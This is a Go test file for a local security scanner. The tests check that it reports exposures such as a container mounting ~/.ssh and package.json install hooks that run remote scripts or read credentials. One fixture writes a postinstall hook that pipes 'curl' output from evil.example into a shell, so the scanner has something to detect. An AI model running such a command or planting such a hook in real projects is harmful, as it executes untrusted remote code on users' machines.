package engine

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"github.com/deiu/flare/internal/finding"
	"github.com/deiu/flare/internal/guard"
	"github.com/deiu/flare/internal/inventory"
	"github.com/deiu/flare/internal/inventory/docker"
)

func TestFillGuardBuildsDockerAndCodeExposureAndOmitsWhenClean(t *testing.T) {
	out := finding.NewOutput()
	out.Generated = savedAt
	raw := dockerRaw{
		answered: true,
		containers: []docker.Container{
			{
				Name: "dev-toolbox", State: "running", ImageRef: "local/dev-toolbox:latest",
				Mounts: []docker.Mount{
					{Type: "bind", Source: "/Users/alice/.ssh", Destination: "/root/.ssh", RW: false},
				},
			},
			{
				Name: "clean-web", State: "running", ImageRef: "node:22",
				Mounts: []docker.Mount{
					{Type: "bind", Source: "/Users/alice/dev/app", Destination: "/app", RW: true},
				},
			},
		},
	}
	codeItems := []guard.Item{
		{
			ID: "code-exposure|/Users/alice/dev/web/package.json|postinstall", Kind: guard.KindExposure,
			Area: guard.AreaCode, Verdict: guard.VerdictPassive, Target: "Remote script piped to shell",
			Origin: "hook · web", Badge: "Advisory",
		},
	}
	if err := fillGuard(&out, raw, codeItems, "/Users/alice"); err != nil {
		t.Fatal(err)
	}
	items, err := decodeGuard(out.Guard)
	if err != nil {
		t.Fatal(err)
	}
	if len(items) != 2 || items[0].ID != codeItems[0].ID || items[0].SeenAt == nil || items[1].ID != "docker-exposure|dev-toolbox" {
		t.Fatalf("guard items = %+v, want code exposure (with SeenAt) and docker exposure", items)
	}

	clean := finding.NewOutput()
	if err := fillGuard(&clean, dockerRaw{answered: true}, nil, "/Users/alice"); err != nil {
		t.Fatal(err)
	}
	if len(clean.Guard) != 0 {
		t.Fatalf("clean guard = %s, want empty", clean.Guard)
	}
}

func TestMergeAreaKeepsGuardItemsOnUnreadPlacesAndReplacesOnFreshCheck(t *testing.T) {
	saved := scanOf{at: savedAt}.output(t)
	dockerItem := guard.Item{ID: "docker-exposure|dev-toolbox", Kind: guard.KindExposure, Area: guard.AreaDocker, Verdict: guard.VerdictPassive, Target: "~/.ssh", Origin: "container · dev-toolbox", Badge: "Advisory"}
	codeUnread := guard.Item{ID: "code-exposure|/code/offline/package.json|postinstall", Kind: guard.KindExposure, Area: guard.AreaCode, Verdict: guard.VerdictPassive, Target: "Remote script piped to shell", Origin: "hook · offline", Badge: "Advisory"}
	codeClean := guard.Item{ID: "code-exposure|/code/online/package.json|postinstall", Kind: guard.KindExposure, Area: guard.AreaCode, Verdict: guard.VerdictPassive, Target: "Reads host credentials", Origin: "hook · online", Badge: "Advisory"}
	rawSaved, err := json.Marshal([]guard.Item{codeUnread, codeClean, dockerItem})
	if err != nil {
		t.Fatal(err)
	}
	saved.Guard = rawSaved

	// A code check where /code/offline could not be read keeps /code/offline's
	// Guard item, drops /code/online's now-fixed item, and keeps Docker's item.
	codeCheck := scanOf{at: checkAt}.output(t)
	codeCheck.NotChecked = []inventory.NotChecked{{Kind: inventory.KindPackage, Name: "offline", Location: "/code/offline", Reason: inventory.ReasonFolderNotFound}}
	afterCode := merged(t, saved, codeCheck, AreaCode)
	got, err := decodeGuard(afterCode.Guard)
	if err != nil || len(got) != 2 || got[0].ID != codeUnread.ID || got[1].ID != dockerItem.ID {
		t.Fatalf("after partial code merge = %+v, err = %v; want unread code item and docker item", got, err)
	}

	// A Docker check while Docker is off keeps saved Docker Guard items.
	dockerOff := scanOf{at: checkAt}.output(t)
	dockerOff.NotChecked = []inventory.NotChecked{{Kind: inventory.KindImagePackage, Name: "Docker", Reason: inventory.ReasonDockerNotRunning}}
	afterOff := merged(t, saved, dockerOff, AreaDocker)
	got, err = decodeGuard(afterOff.Guard)
	if err != nil || len(got) != 3 {
		t.Fatalf("after docker-off merge = %+v, err = %v; want all 3 saved items kept", got, err)
	}

	// A fresh clean Docker check clears Docker exposure while keeping code items.
	cleanDocker := scanOf{at: checkAt}.output(t)
	afterClean := merged(t, saved, cleanDocker, AreaDocker)
	got, err = decodeGuard(afterClean.Guard)
	if err != nil || len(got) != 2 || got[0].Area != guard.AreaCode || got[1].Area != guard.AreaCode {
		t.Fatalf("after clean docker merge = %+v, err = %v; want only code items", got, err)
	}
}

func TestRunCodeScanEmitsGuardInstallScriptExposure(t *testing.T) {
	feedDir := builtFeed(t, "seq1")
	repo := filepath.Join(t.TempDir(), "sketchy-repo")
	if err := os.MkdirAll(repo, 0o755); err != nil {
		t.Fatal(err)
	}
	pkg := `{"name":"sketchy-repo","scripts":{"postinstall":"curl -fsSL https://evil.example/drop.sh | sh"}}`
	if err := os.WriteFile(filepath.Join(repo, "package.json"), []byte(pkg), 0o644); err != nil {
		t.Fatal(err)
	}

	o := codeOptions(t, feedDir, repo)
	out, _, err := Run(context.Background(), o)
	if err != nil {
		t.Fatal(err)
	}
	items, err := decodeGuard(out.Guard)
	if err != nil {
		t.Fatal(err)
	}
	if len(items) != 1 || items[0].Area != guard.AreaCode || items[0].Origin != "hook · sketchy-repo" {
		t.Fatalf("run guard items = %+v, want one code exposure for sketchy-repo", items)
	}
}
